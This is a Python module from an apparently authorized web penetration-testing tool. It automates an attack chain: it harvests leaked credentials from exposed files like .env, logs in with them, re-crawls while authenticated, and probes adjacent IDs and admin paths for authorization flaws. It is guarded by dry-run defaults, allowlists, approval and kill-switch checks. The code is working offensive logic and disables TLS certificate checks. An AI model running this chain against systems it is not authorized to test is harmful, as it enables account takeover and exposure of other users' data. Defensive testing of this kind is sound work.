"""Stateful attack-chain executor: leaked creds -> login -> authz.

The correlator used to emit template chains and the verifier probed
steps independently without carrying state, so a real
``/.env`` -> login -> session -> IDOR chain was found link-by-link
but never executed.  This executor closes that gap:

1. **Credential capture** from findings: exposed-file / secrets
   finding URLs are re-fetched (in-memory only) and parsed for
   ``KEY=value`` credentials; finding evidence text is parsed too.
   Secret values never enter the report, audit log, or findings --
   only key names and source URLs are recorded.
2. **Login**: login forms are discovered from the crawled surface
   (plus conventional paths), form fields (incl. hidden CSRF) are
   parsed, and captured credentials are submitted.  The session
   (cookies and/or bearer token from a JSON response) is carried in
   memory between steps.
3. **Authenticated re-crawl**: known endpoints and links from
   authenticated pages are re-fetched with the session, bounded.
4. **Authz intents**: numeric-ID endpoints get adjacent-ID
   differential checks (session vs anonymous vs not-found baseline)
   and admin-shaped endpoints get anonymous-vs-session checks.

Rails (fail-closed, same shape as the live red-team core):
``--chain-executor`` opt-in, dry-run by default (plan only, zero
requests), execution requires ``--chain-execute`` + ``--authorized``
+ an explicit allowlist (``--live-allowlist``/``--scope-hosts``)
covering the target host + the state-changing approval gate + kill
switch checked before every step + every decision audited.

Verdict discipline: ``verified`` only when login demonstrably
succeeded *and* an authz proof executed with the captured session.
Anything else is ``planned`` / ``denied`` / ``inconclusive`` --
template correlation alone never upgrades a chain.
"""

from __future__ import annotations

import hashlib
import json
import re
import ssl
import time
import urllib.error
import urllib.parse
import urllib.request
from datetime import datetime, timezone
from html.parser import HTMLParser
from typing import Any, Dict, List, Optional, Tuple

from .approvals import ApprovalGate
from .http_budget import BudgetExceeded, acquire_budget
from .ledger import record_exchange, redact_url
from .live_redteam import TargetAllowlist
from .models import Finding, ScanResult, Severity
from .universal import AuditLog, KillSwitch, KillSwitchEngaged

_MAX_CRED_SOURCES = 8
_MAX_LOGIN_ATTEMPTS = 6
_MAX_RECRAWL = 25
_MAX_AUTHZ = 12
_MAX_BODY = 512 * 1024

_USER_KEYS = ("admin_user", "admin_username", "db_user", "db_username",
              "database_user", "username", "user_name", "login_user",
              "app_user", "auth_user", "email", "admin_email")
_PASS_KEYS = ("admin_password", "admin_pass", "db_password", "db_pass",
              "database_password", "password", "passwd", "user_password",
              "login_password", "app_password", "auth_password")
_PLACEHOLDERS = {"", "password", "changeme", "example", "placeholder",
                 "your_password", "xxx", "secret", "null", "none"}
_LOGIN_PATHS = ("/login", "/api/login", "/auth/login", "/signin",
                "/api/auth/login", "/admin/login")
_ADMIN_HINTS = ("/admin", "/internal", "/manage", "/dashboard",
                "/api/admin", "/settings", "/account")


def _now() -> str:
    return datetime.now(timezone.utc).isoformat()


def _hash(body: str) -> str:
    return hashlib.sha256(body.encode("utf-8", "ignore")).hexdigest()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


class _FormParser(HTMLParser):
    def __init__(self) -> None:
        super().__init__()
        self.forms: List[Dict[str, Any]] = []
        self.links: List[str] = []
        self._form: Optional[Dict[str, Any]] = None

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == "a" and a.get("href"):
            self.links.append(a["href"])
        elif tag == "form":
            self._form = {"action": a.get("action", ""),
                          "method": (a.get("method") or "GET").upper(),
                          "fields": []}
            self.forms.append(self._form)
        elif tag == "input" and self._form is not None and a.get("name"):
            self._form["fields"].append({
                "name": a["name"],
                "type": (a.get("type") or "text").lower(),
                "value": a.get("value", "")})

    def handle_endtag(self, tag):
        if tag == "form":
            self._form = None


def _parse_kv_credentials(text: str) -> Dict[str, str]:
    """KEY=value / KEY: value credential pairs from leaked text."""
    out: Dict[str, str] = {}
    for line in (text or "").splitlines():
        m = re.match(r"""\s*(?:export\s+)?([A-Za-z_][A-Za-z0-9_.-]*)
                        \s*[:=]\s*['"]?([^'"\s#]+)['"]?\s*$""",
                     line, re.VERBOSE)
        if not m:
            continue
        key, val = m.group(1).lower(), m.group(2).strip()
        if val.lower() in _PLACEHOLDERS or len(val) < 3:
            continue
        if key in _USER_KEYS or key in _PASS_KEYS:
            out[key] = val
    # JSON-ish "password": "value"
    for m in re.finditer(r'"([A-Za-z_][A-Za-z0-9_]*)"\s*:\s*"([^"]{3,})"',
                         text or ""):
        key = m.group(1).lower()
        if (key in _USER_KEYS or key in _PASS_KEYS) and \
                m.group(2).lower() not in _PLACEHOLDERS:
            out.setdefault(key, m.group(2))
    return out


def _credential_candidates(creds: Dict[str, str]) -> List[Tuple[str, str, str]]:
    """(username, password, password_key) attempts, bounded, deduped."""
    users = [creds[k] for k in _USER_KEYS if k in creds]
    attempts: List[Tuple[str, str, str]] = []
    seen = set()
    for pkey in _PASS_KEYS:
        if pkey not in creds:
            continue
        # Prefer a username from the same family (db_user/db_password).
        family = pkey.split("_")[0]
        paired = [creds[k] for k in _USER_KEYS
                  if k in creds and k.split("_")[0] == family]
        for user in (paired or users or ["admin"]):
            pair = (user, creds[pkey])
            if pair in seen:
                continue
            seen.add(pair)
            attempts.append((user, creds[pkey], pkey))
    return attempts[:_MAX_LOGIN_ATTEMPTS]


class _Session:
    """In-memory carried state: cookies + optional bearer token."""

    def __init__(self) -> None:
        self.cookies: Dict[str, str] = {}
        self.token = ""

    def absorb(self, headers: Any, body: str = "") -> None:
        try:
            items = headers.items() if hasattr(headers, "items") else []
        except Exception:
            items = []
        for k, v in items:
            if k.lower() == "set-cookie":
                first = str(v).split(";", 1)[0]
                if "=" in first:
                    name, val = first.split("=", 1)
                    if val.strip() and val.strip().lower() not in (
                            "deleted", "null"):
                        self.cookies[name.strip()] = val.strip()
        if body and not self.token:
            try:
                data = json.loads(body)
            except (ValueError, TypeError):
                data = None
            if isinstance(data, dict):
                for key in ("access_token", "token", "auth_token", "jwt"):
                    val = data.get(key)
                    if isinstance(val, str) and len(val) >= 8:
                        self.token = val
                        break

    @property
    def has_state(self) -> bool:
        return bool(self.cookies or self.token)

    def headers(self) -> Dict[str, str]:
        out: Dict[str, str] = {}
        if self.cookies:
            out["Cookie"] = "; ".join(f"{k}={v}"
                                      for k, v in self.cookies.items())
        if self.token:
            out["Authorization"] = f"Bearer {self.token}"
        return out


class ChainExecutor:
    def __init__(self, recon: Any, settings: Any,
                 approval_gate: Any = None) -> None:
        self.recon = recon
        self.settings = settings
        self.target = str(getattr(settings, "url", "") or
                          getattr(recon, "url", "") or "")
        self.execute = bool(getattr(settings, "chain_execute", False))
        self.audit = AuditLog(
            path=getattr(settings, "audit_log_path", "") or "")
        self.kill = KillSwitch(
            path=getattr(settings, "kill_switch_file", "") or "",
            engaged=bool(getattr(settings, "kill_switch", False)))
        self.gate = approval_gate or ApprovalGate(
            getattr(settings, "approval_policy", "") or None,
            decider=getattr(settings, "approval_decider", "operator"))
        self.allowlist = TargetAllowlist.parse(
            getattr(settings, "live_allowlist", "") or
            getattr(settings, "scope_hosts", "") or "")
        self.session = _Session()
        self.steps: List[Dict[str, Any]] = []
        self.requests = 0
        self._ctx = ssl.create_default_context()
        self._ctx.check_hostname = False
        self._ctx.verify_mode = ssl.CERT_NONE

    # -- rails ---------------------------------------------------------
    def _step(self, step: str, status: str, detail: str = "",
              **extra: Any) -> None:
        entry = {"step": step, "status": status, "detail": detail,
                 "at": _now()}
        entry.update(extra)
        self.steps.append(entry)
        self.audit.record(
            f"chain:{step}", mode="chain", target=redact_url(self.target),
            decision=status, detail=detail[:300],
            decider=getattr(self.settings, "approval_decider", "operator")
            or "operator")

    def _rails_denial(self) -> str:
        """Empty string when execution may proceed; else the denial."""
        if self.kill.engaged:
            return "kill switch engaged"
        if not getattr(self.settings, "authorized", False):
            return "chain execution requires --authorized"
        if not self.allowlist:
            return ("explicit target allowlist required "
                    "(--live-allowlist or --scope-hosts)")
        if not self.allowlist.matches_host(self.target):
            return f"target not in allowlist: {redact_url(self.target)}"
        if not self.gate.check("chain_executor", "state-changing"):
            return "state-changing approval gate denied"
        return ""

    def _check_kill(self, step: str) -> None:
        try:
            self.kill.check(f"chain:{step}")
        except KillSwitchEngaged:
            self._step(step, "denied", "kill switch engaged")
            raise

    # -- HTTP (state-carrying, budget-aware, ledger-recorded) ----------
    def _request(self, url: str, method: str = "GET",
                 data: Optional[Dict[str, str]] = None,
                 json_body: Optional[Dict[str, Any]] = None,
                 use_session: bool = True,
                 extra_headers: Optional[Dict[str, str]] = None,
                 absorb: bool = True,
                 ) -> Tuple[int, Dict[str, str], str]:
        acquire_budget("chain_executor", settings=self.settings)
        headers = {"User-Agent": getattr(self.settings, "user_agent", "")
                   or "WebRipper-Chain/5.0", "Accept": "*/*"}
        if use_session:
            headers.update(self.session.headers())
        if extra_headers:
            headers.update(extra_headers)
        body_bytes = None
        if json_body is not None:
            body_bytes = json.dumps(json_body).encode()
            headers["Content-Type"] = "application/json"
        elif data is not None:
            body_bytes = urllib.parse.urlencode(data).encode()
            headers["Content-Type"] = "application/x-www-form-urlencoded"
        handlers: List[Any] = [urllib.request.HTTPSHandler(context=self._ctx),
                               _NoRedirect(),
                               urllib.request.ProxyHandler({})]
        proxy = getattr(self.settings, "proxy", "") or ""
        if proxy:
            handlers[-1] = urllib.request.ProxyHandler(
                {"http": proxy, "https": proxy})
        opener = urllib.request.build_opener(*handlers)
        req = urllib.request.Request(url, data=body_bytes, headers=headers,
                                     method=method)
        timeout = float(getattr(self.settings, "timeout", 10) or 10)
        delay = float(getattr(self.settings, "delay", 0.0) or 0.0)
        if delay > 0:
            time.sleep(delay)
        self.requests += 1
        started = time.perf_counter()
        status, resp_headers, body, error = 0, {}, "", ""
        try:
            with opener.open(req, timeout=timeout) as resp:
                status = resp.status
                resp_headers = dict(resp.headers.items())
                body = resp.read(_MAX_BODY).decode("utf-8", "ignore")
        except urllib.error.HTTPError as exc:
            status = exc.code
            resp_headers = dict(exc.headers.items()) if exc.headers else {}
            try:
                body = exc.read(_MAX_BODY).decode("utf-8", "ignore")
            except Exception:
                body = ""
        except Exception as exc:  # transport error -> inconclusive step
            error = str(exc)[:200]
        record_exchange(method=method, url=url, status=status,
                        source="chain_executor", request_body=body_bytes,
                        request_headers=headers,
                        response_headers=resp_headers, response_body=body,
                        elapsed_ms=(time.perf_counter() - started) * 1000,
                        error=error)
        if absorb and status:
            self.session.absorb(resp_headers, body)
        return status, resp_headers, body

    def _in_scope(self, url: str) -> bool:
        parsed = urllib.parse.urlparse(url)
        target = urllib.parse.urlparse(self.target)
        return (parsed.scheme in ("http", "https")
                and parsed.netloc.lower() == target.netloc.lower())

    # -- surface ---------------------------------------------------------
    def _surface_urls(self) -> List[str]:
        urls: List[str] = []
        seen = set()

        def add(raw: Any) -> None:
            if not isinstance(raw, str) or not raw.strip():
                return
            url = urllib.parse.urljoin(self.target, raw.strip()).split("#")[0]
            if url not in seen and self._in_scope(url):
                seen.add(url)
                urls.append(url)

        rip = getattr(self.recon, "rip_report", None)
        for page in getattr(rip, "pages", []) or []:
            add(page)
        for f in getattr(rip, "files", []) or []:
            add(getattr(f, "url", ""))
        for req in getattr(rip, "captured_requests", []) or []:
            if isinstance(req, dict):
                add(req.get("url", ""))
        for result in getattr(self.recon, "scan_results", []) or []:
            for finding in getattr(result, "findings", []) or []:
                add(getattr(finding, "url", ""))
        add(self.target)
        return urls

    def _cred_source_urls(self) -> List[str]:
        urls: List[str] = []
        for result in getattr(self.recon, "scan_results", []) or []:
            for finding in getattr(result, "findings", []) or []:
                cat = str(getattr(finding, "category", "")).lower()
                title = str(getattr(finding, "title", "")).lower()
                url = str(getattr(finding, "url", "") or "")
                if not url.startswith(("http://", "https://")):
                    continue
                path = urllib.parse.urlparse(url).path.lower()
                if cat in ("secrets", "paths", "exposed_files") or \
                        any(h in path for h in (".env", "config", "secret",
                                                "credential", ".git")) or \
                        "exposed" in title or "secret" in title:
                    if url not in urls and self._in_scope(url):
                        urls.append(url)
        return urls[:_MAX_CRED_SOURCES]

    # -- steps -----------------------------------------------------------
    def _capture_credentials(self) -> Dict[str, str]:
        creds: Dict[str, str] = {}
        sources: List[str] = []
        # Evidence text first (no requests), then re-fetch exposed files.
        for result in getattr(self.recon, "scan_results", []) or []:
            for finding in getattr(result, "findings", []) or []:
                for text in (getattr(finding, "evidence", ""),
                             getattr(finding, "description", "")):
                    found = _parse_kv_credentials(str(text or ""))
                    if found:
                        creds.update(found)
                        sources.append("finding-evidence")
        for url in self._cred_source_urls():
            self._check_kill("credential_capture")
            try:
                status, _h, body = self._request(url, use_session=False)
            except BudgetExceeded:
                self._step("credential_capture", "inconclusive",
                           "http budget exhausted")
                break
            if status == 200 and body:
                found = _parse_kv_credentials(body)
                if found:
                    creds.update(found)
                    sources.append(redact_url(url))
        keys = sorted(creds)
        self._step("credential_capture",
                   "executed" if creds else "inconclusive",
                   f"captured credential keys {keys} from "
                   f"{sorted(set(sources))} (values never recorded)",
                   credential_keys=keys, sources=sorted(set(sources)))
        return creds

    def _login_candidates(self, surface: List[str]) -> List[str]:
        out: List[str] = []
        for url in surface:
            path = urllib.parse.urlparse(url).path.lower()
            if any(h in path for h in ("login", "signin", "sign-in",
                                       "auth")) and url not in out:
                out.append(url)
        for path in _LOGIN_PATHS:
            url = urllib.parse.urljoin(self.target, path)
            if url not in out:
                out.append(url)
        return out[:8]

    def _try_login(self, creds: Dict[str, str],
                   surface: List[str]) -> bool:
        attempts = _credential_candidates(creds)
        if not attempts:
            self._step("login", "inconclusive",
                       "no usable credential candidates captured")
            return False
        for login_url in self._login_candidates(surface):
            self._check_kill("login")
            try:
                status, _h, body = self._request(login_url,
                                                 use_session=False)
            except BudgetExceeded:
                self._step("login", "inconclusive",
                           "http budget exhausted")
                return False
            if status == 0:
                continue
            parser = _FormParser()
            try:
                parser.feed(body or "")
            except Exception:
                pass
            forms = [f for f in parser.forms
                     if any(fl["type"] == "password" for fl in f["fields"])]
            for user, password, pkey in attempts:
                self._check_kill("login")
                if forms:
                    form = forms[0]
                    action = urllib.parse.urljoin(
                        login_url, form["action"] or login_url)
                    if not self._in_scope(action):
                        continue
                    fields: Dict[str, str] = {}
                    for fl in form["fields"]:
                        lname = fl["name"].lower()
                        if fl["type"] == "password" or "pass" in lname:
                            fields[fl["name"]] = password
                        elif any(h in lname for h in
                                 ("user", "email", "login", "name")):
                            fields[fl["name"]] = user
                        elif fl["type"] == "hidden":
                            fields[fl["name"]] = fl["value"]
                    try:
                        st, hdrs, resp_body = self._request(
                            action, method="POST", data=fields)
                    except BudgetExceeded:
                        self._step("login", "inconclusive",
                                   "http budget exhausted")
                        return False
                else:
                    # JSON login endpoint shape.
                    try:
                        st, hdrs, resp_body = self._request(
                            login_url, method="POST",
                            json_body={"username": user,
                                       "password": password})
                    except BudgetExceeded:
                        self._step("login", "inconclusive",
                                   "http budget exhausted")
                        return False
                if self._login_succeeded(st, hdrs, resp_body):
                    self._step(
                        "login", "executed",
                        f"authenticated via {redact_url(login_url)} using "
                        f"captured key '{pkey}' (value never recorded); "
                        f"session state captured "
                        f"({'cookie' if self.session.cookies else ''}"
                        f"{'+token' if self.session.token else ''})",
                        login_url=redact_url(login_url),
                        credential_key=pkey, http_status=st)
                    return True
        self._step("login", "inconclusive",
                   "captured credentials did not authenticate at any "
                   "discovered login endpoint")
        return False

    def _login_succeeded(self, status: int, headers: Dict[str, str],
                         body: str) -> bool:
        if status == 0 or status in (401, 403):
            return False
        if not self.session.has_state:
            return False
        location = ""
        for k, v in headers.items():
            if k.lower() == "location":
                location = v
        if status in (301, 302, 303, 307, 308) and location and \
                not any(h in location.lower()
                        for h in ("login", "signin", "error")):
            return True
        if status == 200 and self.session.token:
            return True
        if status == 200 and self.session.cookies and \
                not re.search(r'type=["\']password', body or "", re.I):
            return True
        return False

    def _authenticated_recrawl(self, surface: List[str]) -> List[str]:
        self._check_kill("authenticated_recrawl")
        queue = list(dict.fromkeys(surface))[:_MAX_RECRAWL]
        seen = set(queue)
        authed_ok: List[str] = []
        idx = 0
        while idx < len(queue) and len(authed_ok) < _MAX_RECRAWL:
            url = queue[idx]
            idx += 1
            self._check_kill("authenticated_recrawl")
            try:
                status, _h, body = self._request(url)
            except BudgetExceeded:
                self._step("authenticated_recrawl", "inconclusive",
                           "http budget exhausted")
                break
            if status == 200:
                authed_ok.append(url)
                parser = _FormParser()
                try:
                    parser.feed(body or "")
                except Exception:
                    pass
                for link in parser.links:
                    nxt = urllib.parse.urljoin(url, link).split("#")[0]
                    if nxt not in seen and self._in_scope(nxt) and \
                            len(queue) < _MAX_RECRAWL * 2:
                        seen.add(nxt)
                        queue.append(nxt)
        self._step("authenticated_recrawl", "executed",
                   f"{len(authed_ok)} endpoint(s) reachable with captured "
                   f"session of {idx} probed",
                   authenticated_endpoints=[redact_url(u)
                                            for u in authed_ok[:25]])
        return authed_ok

    def _authz_intents(self, surface: List[str],
                       authed_ok: List[str]) -> List[Dict[str, Any]]:
        proofs: List[Dict[str, Any]] = []
        candidates = list(dict.fromkeys(surface + authed_ok))
        # Adjacent-ID differential: session vs anonymous vs not-found.
        id_urls = []
        for url in candidates:
            path = urllib.parse.urlparse(url).path
            m = re.search(r"/(\d+)(?:/|$)", path)
            if m:
                id_urls.append((url, int(m.group(1))))
        for url, oid in id_urls[:_MAX_AUTHZ]:
            self._check_kill("authz_intents")
            for adj in (oid + 1, oid - 1):
                if adj < 0:
                    continue
                adj_url = re.sub(r"/\d+(?=/|$)", f"/{adj}", url, count=1)
                nf_url = re.sub(r"/\d+(?=/|$)", f"/{oid + 999999999}",
                                url, count=1)
                try:
                    s_adj, _h, b_adj = self._request(adj_url)
                    s_anon, _h2, b_anon = self._request(
                        adj_url, use_session=False)
                    s_nf, _h3, b_nf = self._request(nf_url)
                except BudgetExceeded:
                    self._step("authz_intents", "inconclusive",
                               "http budget exhausted")
                    return proofs
                if s_adj == 200 and b_adj.strip() and \
                        b_adj != b_nf and s_nf != 200:
                    fields = sorted(set(re.findall(
                        r'"([A-Za-z_][A-Za-z0-9_]*)"\s*:', b_adj)))[:12]
                    proofs.append({
                        "kind": "adjacent_id_authz",
                        "url": redact_url(adj_url),
                        "original_url": redact_url(url),
                        "session_status": s_adj,
                        "anonymous_status": s_anon,
                        "not_found_status": s_nf,
                        "record_fields": fields,
                        "body_sha256": _hash(b_adj),
                        "anonymous_body_sha256": _hash(b_anon),
                    })
                    break
        # Admin-shaped endpoints: anonymous denied, session allowed.
        for url in candidates:
            path = urllib.parse.urlparse(url).path.lower()
            if not any(h in path for h in _ADMIN_HINTS):
                continue
            if len(proofs) >= _MAX_AUTHZ:
                break
            self._check_kill("authz_intents")
            try:
                s_anon, _h, _b = self._request(url, use_session=False,
                                               absorb=False)
                s_sess, _h2, b_sess = self._request(url)
            except BudgetExceeded:
                break
            if s_anon in (401, 403) and s_sess == 200 and b_sess.strip():
                proofs.append({
                    "kind": "authenticated_admin_access",
                    "url": redact_url(url),
                    "anonymous_status": s_anon,
                    "session_status": s_sess,
                    "body_sha256": _hash(b_sess),
                })
        self._step("authz_intents",
                   "executed" if proofs else "inconclusive",
                   f"{len(proofs)} executed authz proof(s) with captured "
                   f"session state",
                   proofs=proofs)
        return proofs

    # -- main ------------------------------------------------------------
    def run(self) -> Dict[str, Any]:
        surface = self._surface_urls()
        follow_ons = [
            {"check_family": "credential-reuse", "scanner": "chain_executor",
             "endpoint": redact_url(self.target),
             "title": "Captured credentials authenticate at login"},
            {"check_family": "authenticated-authz", "scanner": "bola",
             "endpoint": redact_url(self.target),
             "title": "Captured session reaches other objects/admin"},
        ]
        base: Dict[str, Any] = {
            "enabled": True, "dry_run": not self.execute,
            "target": redact_url(self.target),
            "steps": self.steps, "session_captured": False,
            "authz_proofs": [], "follow_on_hypotheses": follow_ons,
            "requests_sent": 0, "findings": [],
        }
        if not self.execute:
            denial = ""
            # Dry-run still surfaces rail problems in the plan.
            if self.kill.engaged:
                denial = "kill switch engaged"
            self._step("plan", "planned",
                       "dry-run: would capture credentials from findings, "
                       "log in, re-crawl authenticated, and run authz "
                       "intents; pass --chain-execute with --authorized "
                       "and --live-allowlist to execute"
                       + (f" (note: {denial})" if denial else ""))
            base["verdict"] = "planned"
            return base
        denial = self._rails_denial()
        if denial:
            self._step("rails", "denied", denial)
            base["verdict"] = "denied"
            base["denial_reason"] = denial
            return base
        self._step("rails", "executed",
                   "authorized + allowlist + state-changing approval + "
                   "kill switch clear; executing stateful chain")
        try:
            creds = self._capture_credentials()
            logged_in = bool(creds) and self._try_login(creds, surface)
            base["session_captured"] = bool(
                logged_in and self.session.has_state)
            proofs: List[Dict[str, Any]] = []
            if logged_in:
                authed_ok = self._authenticated_recrawl(surface)
                proofs = self._authz_intents(surface, authed_ok)
            base["authz_proofs"] = proofs
            base["requests_sent"] = self.requests
            if logged_in and proofs:
                base["verdict"] = "verified"
                base["findings"] = [self._chain_finding(proofs)]
            elif logged_in:
                base["verdict"] = "inconclusive"
                base["reason"] = ("login executed but no authz proof "
                                  "reproduced with captured session")
            else:
                base["verdict"] = "inconclusive"
                base["reason"] = ("credential capture/login did not "
                                  "produce a session")
        except KillSwitchEngaged:
            base["verdict"] = "denied"
            base["denial_reason"] = "kill switch engaged"
            base["requests_sent"] = self.requests
        base["audit_entries"] = len(self.audit.entries)
        return base

    def _chain_finding(self, proofs: List[Dict[str, Any]]) -> Finding:
        first = proofs[0]
        quote = ""
        if first.get("record_fields"):
            quote = f'"{first["record_fields"][0]}"'
        return Finding(
            severity=Severity.CRITICAL, category="chain_executor",
            title="Executed chain: leaked credentials -> login -> "
                  "authenticated authz access",
            description=(
                "Stateful chain executed end-to-end with carried session "
                "state: credentials captured from an exposed-file/secrets "
                "finding authenticated at the login endpoint, the "
                "captured session re-crawled authenticated surface, and "
                "authz intents produced executed proof. Secret and "
                "session values are never recorded."),
            evidence=(f"authz proof: {first.get('kind')} "
                      f"{first.get('url')} session_status="
                      f"{first.get('session_status')} "
                      f"anonymous_status={first.get('anonymous_status')} "
                      f"body_sha256={first.get('body_sha256', '')[:16]}"),
            url=str(first.get("url") or self.target),
            confidence="VERIFIED",
            remediation=("Rotate the leaked credentials, remove the "
                         "exposed file, and enforce object/function-level "
                         "authorization server-side."),
            metadata={
                "proof": {
                    "validator": "chain_executor",
                    "verified_at": _now(),
                    "steps": [s["step"] for s in self.steps
                              if s["status"] == "executed"],
                    "authz_proofs": proofs,
                    "evidence_quote": quote,
                    "captured_response": {"body": quote},
                },
                "proof_attached": True,
                "classification": "EXECUTED_CREDENTIAL_CHAIN",
            })


def run_chain_executor(recon: Any, settings: Any,
                       approval_gate: Any = None) -> Dict[str, Any]:
    """Run (or plan) the stateful chain; returns a JSON-safe summary.

    The summary's ``findings`` list carries Finding objects for the
    worker to merge; callers serializing the summary must drop it.
    """
    return ChainExecutor(recon, settings,
                         approval_gate=approval_gate).run()


def chain_scan_result(result: Dict[str, Any]) -> ScanResult:
    findings = list(result.get("findings") or [])
    summary = {k: v for k, v in result.items() if k != "findings"}
    return ScanResult(
        scanner_name="chain_executor",
        description="Stateful leaked-creds -> login -> authz chain executor",
        findings=findings,
        metadata={"chain_execution": summary})
